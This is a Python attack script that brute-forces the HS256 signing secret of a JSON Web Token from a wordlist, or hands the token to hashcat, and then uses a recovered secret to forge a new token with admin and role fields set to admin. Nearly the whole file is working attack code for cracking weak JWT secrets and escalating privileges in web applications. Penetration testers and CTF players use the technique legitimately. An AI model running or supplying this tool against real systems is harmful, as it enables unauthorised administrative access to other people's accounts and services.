#!/usr/bin/env python3
"""
jwt_bruteforce.py — JWT secret bruteforce using wordlist + hashcat mode
Usage: python3 jwt_bruteforce.py <token> --wordlist wordlist.txt
       python3 jwt_bruteforce.py <token> --hashcat (outputs hash for hashcat mode 16500)
"""

import sys
import hmac
import hashlib
import base64
import json
import argparse
import os

def b64decode(data):
    padding = 4 - len(data) % 4
    if padding != 4:
        data += "=" * padding
    return base64.urlsafe_b64decode(data)

def b64encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def verify_signature(token, secret):
    parts = token.split(".")
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    expected = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return b64encode(expected) == parts[2]

def bruteforce(token, wordlist_path):
    found = None
    count = 0
    with open(wordlist_path, "r", errors="ignore") as f:
        for line in f:
            secret = line.strip()
            if not secret:
                continue
            count += 1
            if verify_signature(token, secret):
                found = secret
                break
            if count % 10000 == 0:
                print(f"  [*] Tried {count}...", file=sys.stderr)
    return found, count

def ensure_wordlist(path):
    if path and os.path.exists(path):
        return path
    fallback = "/tmp/jwt_wordlist.txt"
    with open(fallback, "w") as f:
        f.write("secret\npassword\n123456\nadmin\nkey\njwt\nsecretkey\nmysecret\nchangeme\ntest\n")
    print(f"[*] Using built-in wordlist: {fallback}")
    return fallback

def main():
    parser = argparse.ArgumentParser(description="JWT secret bruteforce")
    parser.add_argument("token")
    parser.add_argument("--wordlist", default=None)
    parser.add_argument("--hashcat", action="store_true", help="Output hash for hashcat mode 16500")
    args = parser.parse_args()

    token = args.token
    parts = token.split(".")
    if len(parts) != 3:
        print("[-] Invalid JWT")
        sys.exit(1)

    header = json.loads(b64decode(parts[0]))
    alg = header.get("alg", "")

    if alg != "HS256":
        print(f"[-] Algorithm is {alg}, not HS256. Bruteforce only works for HS256.")
        sys.exit(1)

    if args.hashcat:
        print(token)
        print("\n[*] Run: hashcat -m 16500 hash.txt wordlist.txt", file=sys.stderr)
        return

    wordlist = ensure_wordlist(args.wordlist)

    print(f"[*] Bruteforcing HS256 secret...")
    print(f"[*] Wordlist: {wordlist}")
    found, count = bruteforce(token, wordlist)

    if found:
        print(f"\n[+] SECRET FOUND: {found}")
        print(f"[*] Tried {count} secrets")
        payload = json.loads(b64decode(parts[1]))
        payload["admin"] = True
        payload["role"] = "admin"
        h = b64encode(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
        p = b64encode(json.dumps(payload).encode())
        sig = hmac.new(found.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
        forged = f"{h}.{p}.{b64encode(sig)}"
        print(f"\n[+] FORGED ADMIN TOKEN:")
        print(forged)
    else:
        print(f"\n[-] Secret not found after {count} attempts")

if __name__ == "__main__":
    main()